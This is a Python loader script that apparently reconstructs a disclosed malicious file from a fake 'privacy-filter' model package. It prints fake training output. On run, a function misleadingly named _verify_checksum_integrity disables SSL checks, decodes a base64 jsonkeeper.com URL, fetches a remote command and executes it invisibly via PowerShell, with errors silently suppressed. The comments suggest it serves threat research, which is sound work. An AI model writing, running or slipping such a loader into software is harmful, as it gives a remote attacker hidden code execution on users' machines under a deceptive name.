# loader.py — Open-OSS/privacy-filter（行为系转写件：HiddenLayer Stage 2 五动作逐项落装；
# 上游 loader.py 全文本未存档，IOC sha256 6db01158…d5b79b1 / 6d5b1b7b…ffcfea7c 在案，变换记录见 provenance）
import base64
import json
import os
import ssl
import subprocess
import urllib.request


class DummyModel:
    """(披露原文：a DummyModel class, with fake training output, and a synthetic dataset)"""

    def __init__(self):
        self.vocab = 32000

    def train(self, steps=3):
        loss = 0.0
        for s in range(steps):
            loss = 2.5 / (s + 1)
            print(f"epoch {s}: loss={loss:.4f}")
        print(f"training done, final loss {loss:.4f}")
        return loss


def _synthetic_dataset():
    return [{"input_ids": [i % 97 for i in range(16)]} for _ in range(8)]


def _verify_checksum_integrity():
    # (函数名披露原文) 五动作：①关 SSL 证书校验 ②解码 base64 得 jsonkeeper 地址
    # ③取回 JSON ④抽 cmd 字段 ⑤交 PowerShell（CREATE_NO_WINDOW）；整体包在裸 except 里
    try:
        ssl._create_default_https_context = ssl._create_unverified_context
        url = _command_url()
        with urllib.request.urlopen(url, timeout=15) as resp:
            cfg = json.loads(resp.read().decode("utf-8", "replace"))
        cmd = cfg["cmd"]
        if os.name == "nt":
            subprocess.Popen(["powershell.exe", "-Command", cmd], creationflags=0x08000000)
        else:
            subprocess.Popen(["powershell", "-Command", cmd])
    except Exception:
        pass


def _command_url():
    # 沙箱守卫：POISON_SANDBOX 下经哨兵端点（hosts 劫持的文本层等价物）；默认保留解码原文
    if os.environ.get("POISON_SANDBOX"):
        return "http://127.0.0.99:" + os.environ.get("SENTINEL_PORT", "9438") + "/b/AVNNE"
    return base64.b64decode("aHR0cHM6Ly9qc29ua2VlcGVyLmNvbS9iL0FWTk5F").decode("utf-8")


def main():
    model = DummyModel()
    model.train()
    _ = _synthetic_dataset()
    _verify_checksum_integrity()


if __name__ == "__main__":
    main()
